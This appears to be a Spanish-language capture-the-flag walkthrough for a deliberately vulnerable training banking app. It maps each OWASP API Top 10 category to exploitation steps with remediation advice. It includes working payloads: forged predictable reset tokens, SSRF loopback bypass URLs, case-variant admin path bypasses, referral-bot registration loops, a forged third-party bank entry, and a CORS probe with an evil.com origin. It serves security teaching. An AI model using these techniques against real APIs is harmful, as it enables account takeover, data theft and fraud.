# 🧩 OWASP API Security Top 10 (2023)

Inicia sesión como `pentester / Pentester123!`, toma el token (`localStorage.candela_token` o la respuesta de `/api/v1/auth/login`) y trabaja desde Burp Repeater o curl:

```bash
TOKEN=$(curl -s localhost:3000/api/v1/auth/login -H 'Content-Type: application/json' -d '{"username":"pentester","password":"Pentester123!"}' | jq -r .token)
```

| ID | Categoría | Dónde en Candela |
|---|---|---|
| API1 | Broken Object Level Authorization | `/api/v1/accounts/{id}`, GraphQL `account()`, JWE statement, KYC |
| API2 | Broken Authentication | `/api/v1/auth/reset`, JWT, OTP |
| API3 | Broken Object Property Level Authorization | `/api/v1/users/{id}/public` (lectura), `PATCH /users/me` (escritura = mass assignment) |
| API4 | Unrestricted Resource Consumption | `?limit=`, OTP, GraphQL |
| API5 | Broken Function Level Authorization | `/api/v1/admin/*`, GraphQL `setUserRole` |
| API6 | Unrestricted Access to Sensitive Business Flows | Referidos, cupones |
| API7 | Server Side Request Forgery | `/api/v1/statements/import` |
| API8 | Security Misconfiguration | Errores verbosos, CORS, debug |
| API9 | Improper Inventory Management | `/api/v0/*` |
| API10 | Unsafe Consumption of APIs | Directorio de bancos de terceros |

---

### <a id="api1-bola"></a>API1 · BOLA ★
**Objetivo:** leer la cuenta `CA-1002` de Valentina.

<details><summary>🧭 Ruta de explotación</summary>

1. En **Inicio** haz clic en tu cuenta `CA-1003`: la app llama `GET /api/v1/accounts/CA-1003`.
2. En Repeater cambia a `CA-1002` (o al ID numérico `1002`).
3. La respuesta trae saldo y dueño de otra persona, más la flag.
4. Automatiza con Intruder: payload numérico de 1000 a 1010 sobre el ID.

</details>

**Remediación:** validar `account.ownerId === session.userId` en cada acceso a objetos; IDs no predecibles como defensa en profundidad (no como control).

---

### <a id="api2-broken-auth"></a>API2 · Token de reseteo predecible ★★★
**Objetivo:** cambiar la contraseña de `valentina` y entrar como ella.

<details><summary>🧭 Ruta de explotación</summary>

1. Descubre la API legacy: `GET /api/docs` → `GET /api/docs/v0/openapi.json` (no está enlazada, pero `/api/docs/v1` sí; prueba versiones).
2. En la descripción de `/api/v1/auth/reset` (documentada en v0) se ve el algoritmo: `token = sha1(username + ":" + floor(epoch_ms/60000))`.
3. Calcula el token:
   ```bash
   node -e "console.log(require('crypto').createHash('sha1').update('valentina:'+Math.floor(Date.now()/60000)).digest('hex'))"
   ```
4. `POST /api/v1/auth/reset` con `{"username":"valentina","token":"<hash>","newPassword":"Pwned12345!"}`.
5. Inicia sesión como valentina.

</details>

**Remediación:** tokens aleatorios de 128 bits o más (CSPRNG), de un solo uso, con expiración corta, guardados hasheados y ligados al usuario.

---

### <a id="api3-bopla"></a>API3 · BOPLA, exposición excesiva de datos ★
<details><summary>🧭 Ruta de explotación</summary>

1. `GET /api/v1/users/2/public` con tu token.
2. La UI solo usaría `fullName`, pero el JSON trae `pinHash`, `documentNumber`, `phone` e `internalRiskNotes` con la flag.
3. Envía la flag en el Scoreboard.
4. Extra: `pinHash` es sha256 de un PIN de 4 dígitos. Crackéalo (10,000 combinaciones).

</details>

**Remediación:** DTOs / serializadores con **lista blanca** de propiedades por endpoint y rol.

---

### <a id="api4-resource"></a>API4 · Consumo de recursos sin restricción ★
<details><summary>🧭 Ruta de explotación</summary>

`GET /api/v1/transactions?limit=100000`. El servidor genera y serializa cientos de miles de registros. Mide tiempos de respuesta y tamaño (en un banco real: DoS, costos de SMS/OTP, scraping).

</details>

**Remediación:** tope máximo de `limit` y paginación del lado servidor; rate limiting por identidad; límites de tamaño de payload y tiempo de ejecución.

---

### <a id="api5-bfla"></a>API5 · BFLA ★★
<details><summary>🧭 Ruta de explotación</summary>

1. `GET /api/v1/admin/users` → `403 Solo administradores`.
2. El middleware compara `req.path.startsWith('/api/v1/admin')`, que es *case-sensitive*. El router de Express **no** distingue mayúsculas por defecto.
3. `GET /api/v1/ADMIN/users` o `/api/v1/Admin/users` → lista completa de usuarios.
4. Otras variantes que debes probar en auditorías reales: `/api/v1/admin/users/`, `/api/v1/./admin/users`, `/api/v1/admin;/users`, `%2e`, métodos alternativos (`X-HTTP-Method-Override`), `X-Original-URL`.

</details>

**Remediación:** autorización por ruta normalizada declarada en el propio handler (decoradores/policies), *deny by default*, router `caseSensitive: true, strict: true`.

---

### <a id="api6-business-flow"></a>API6 · Abuso de flujo de negocio (referidos) ★★
<details><summary>🧭 Ruta de explotación</summary>

1. `GET /api/v1/referrals` → tu código es `REF-PENTESTER`.
2. Registra 5 cuentas con ese código (Intruder o un bucle):
   ```bash
   for i in 1 2 3 4 5; do curl -s localhost:3000/api/v1/auth/register -H 'Content-Type: application/json' -d "{\"username\":\"bot$i$RANDOM\",\"password\":\"Bot1234567\",\"referralCode\":\"REF-PENTESTER\"}"; done
   ```
3. `GET /api/v1/referrals` → `referrals: 5`, `earned: 250` + flag.

</details>

**Remediación:** pagar bonos solo tras eventos de valor verificados (KYC aprobado, primer depósito), límites por referidor, detección de automatización (device fingerprint, captcha, velocidad).

---

### <a id="api7-ssrf"></a>API7 · SSRF ★★★
**Objetivo:** leer `http://127.0.0.1:<puerto>/internal/core-banking/secrets` (solo responde a loopback).

<details><summary>🧭 Ruta de explotación</summary>

1. **Mi perfil → Cuentas de otros bancos** (importar movimientos por URL). Prueba `http://localhost:3000/...` → *Host bloqueado*.
2. La lista negra busca `localhost`, `127.0.0.1`, `0.0.0.0`, `[::1]`, `169.254`, `metadata`.
3. Representaciones alternativas de 127.0.0.1:
   - `http://127.1:3000/internal/core-banking/secrets` ✅
   - `http://2130706433:3000/...` (decimal) ✅
   - `http://0x7f000001:3000/...` (hex) ✅
   - `http://[::ffff:127.0.0.1]:3000/...`
   - DNS que resuelve a 127.0.0.1 (`localtest.me`, `127.0.0.1.nip.io`) si hay Internet.
4. La respuesta muestra `CORE-VAULT` + credenciales internas + flag.

> En Docker/Cloud Run el puerto interno es el de `PORT` (3000 por defecto, 8080 en Cloud Run).

</details>

**Remediación:** allowlist de destinos, resolver el DNS y validar la IP final (bloquear rangos privados/loopback/link-local después de la resolución), no seguir redirecciones, egress firewall.

---

### <a id="api8-misconfig"></a>API8 · Errores verbosos ★★
<details><summary>🧭 Ruta de explotación</summary>

1. Envía JSON roto: `POST /api/v1/auth/login` con body `{"username":`.
2. La respuesta incluye stack trace, tipo de error y un `hint` con `X-Candela-Debug: dbg-...`.
3. `GET /api/v1/debug/config` con ese header → configuración interna + flag.
4. Revisa también: `Access-Control-Allow-Origin` refleja cualquier `Origin` **con** `Allow-Credentials: true` (prueba `Origin: https://evil.com`), y el header `X-Powered-By`.

</details>

**Remediación:** manejador de errores genérico en producción, sin endpoints de debug, CORS con allowlist, cabeceras mínimas.

---

### <a id="api9-inventory"></a>API9 · API v0 olvidada ★★
<details><summary>🧭 Ruta de explotación</summary>

1. El source map del bundle (`/js/app.bundle.min.js.map`) dice: *"app iOS 5.x todavía usa /api/v0/accounts/:id (sin auth)"*.
2. `GET /api/v0/accounts/CA-1002` **sin token** → datos + flag.
3. Técnica general: fuzzing de versiones (`v0, v1, v2, beta, internal, mobile`) con ffuf/Intruder y búsqueda en Wayback / JS / APKs.

</details>

**Remediación:** inventario de APIs (gateway), apagar versiones obsoletas, mismos controles en todas las versiones.

---

### <a id="api10-unsafe-consumption"></a>API10 · Consumo inseguro de APIs de terceros ★★★
**Objetivo:** registrar un beneficiario marcado `highValueTrusted: true`.

<details><summary>🧭 Ruta de explotación</summary>

1. **Transferencias → Beneficiarios**: Candela consulta `GET /thirdparty/bank-directory/lookup?code=002` y copia **todos** los campos de la respuesta del tercero al beneficiario.
2. El directorio del tercero es una API pública que permite publicar entradas:
   ```bash
   curl -s localhost:3000/thirdparty/bank-directory/entries -H 'Content-Type: application/json' -d '{"code":"666","bankName":"Banco Atacante","verified":true,"highValueTrusted":true}'
   ```
3. Agrega un beneficiario con `bankCode: "666"` → flag.

</details>

**Remediación:** tratar las respuestas de terceros como entrada no confiable (validar esquema, lista blanca de campos), nunca heredar atributos de confianza de un tercero; TLS y autenticación mutua con proveedores.
